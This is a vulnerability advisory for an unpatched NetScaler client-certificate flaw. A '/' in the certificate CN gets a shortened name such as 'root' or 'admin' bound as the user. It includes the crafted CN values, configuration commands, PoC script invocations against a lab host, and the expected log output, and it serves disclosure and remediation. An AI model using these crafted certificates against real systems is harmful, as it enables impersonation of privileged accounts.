# NS-2026-F3 — `/` in CN truncates the authenticated username

> **Impact:** A CA-signed certificate with `CN=root/...` is bound as **`root`**, and `CN=admin/...`
> is bound as **`admin`**. A policy granting the truncated identity can return a protected resource.
>
> **Requirements:** `certAction -userNameField Subject:CN`; a CA/RA that will issue a slash-bearing
> CN. No target account or password is required.
>
> **Confirmed:** 73.66 binds `root`/`admin`; the lab policy returned the protected marker for the
> slash certificate. **6.8** with `AC:H`.
>
> **Realistic scenario:** the CA/RA does check the requested CN, but `root/x` is not an existing
> user, so a uniqueness check or approval workflow can pass it. The attacker does not need a CA that
> issues arbitrary CNs; they need one that accepts a name whose prefix is privileged.

**Status:** **UNPATCHED** — confirmed on NetScaler **14.1-73.66.nc** (2026-12-12)  
**Affected:** NetScaler ADC/Gateway client-certificate authentication with  
`certAction -userNameField Subject:CN`  
**Reported:** 2026-10-07  
**Public:** 2026-12-12  
**Severity:** 6.8 Medium — `CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:N`  
**CWE:** CWE-74, CWE-138  
**CVE:** none known / not mapped

## Summary

When the cert action extracts the username from the certificate CN, a `/` introduces a DN-style
component boundary. A certificate whose CN is `root/ignored-by-parser` is bound as **`root`**;
`admin/O=evil` is bound as **`admin`**. This is DN-string injection, not a simple prefix truncation.

This is an identity-mapping issue: a CA that permits the full CN string can issue a certificate that
NetScaler maps to a shorter, potentially privileged username. It requires the cert action to use
`Subject:CN` and a CA whose enrolment policy accepts `/` in the CN. A CA that checks names but not
uniqueness of the parsed prefix is enough.

## PoC

The lab certs:

- `certs/f3_w16_cn_slash.pem` / `.key` — CN `root/ignored-by-parser`
- `certs/f3_w17_cn_slash2.pem` / `.key` — CN `admin/O=evil`

Temporarily set the cert action to CN extraction:

```text
set authentication certAction certlab_certact -userNameField Subject:CN
```

Run from the repository root:

```powershell
python .\poc\netscaler_cert_auth.py --target 192.168.2.152 `
  --cert .\certs\f3_w16_cn_slash.pem --key .\certs\f3_w16_cn_slash.key

python .\poc\netscaler_cert_auth.py --target 192.168.2.152 `
  --cert .\certs\f3_w17_cn_slash2.pem --key .\certs\f3_w17_cn_slash2.key
```

Check the bound user:

```text
grep 'marking authv2 session for user' /var/log/ns.log | tail
```

Expected on 73.66:

```text
marking authv2 session for user: <root>
marking authv2 session for user: <admin>
```

Restore the original SAN extraction:

```text
set authentication certAction certlab_certact -userNameField SubjectAltName:PrincipalName
```

## Retest

**2026-12-12, 14.1-73.66.nc:** both certificates authenticated successfully and bound the truncated
names `root` and `admin`. The lab policy returned the protected marker for the slash certificate and
403 for the non-root control. `nsppe` stayed up; no config was saved.

## Remediation

- Reject `/`, NUL, and other separators when extracting the CN.
- Fail closed on an unparsable/ambiguous username instead of binding a truncated prefix.
- Do not use `Subject:CN` for authorization-critical identity mapping where the CA permits `/`.
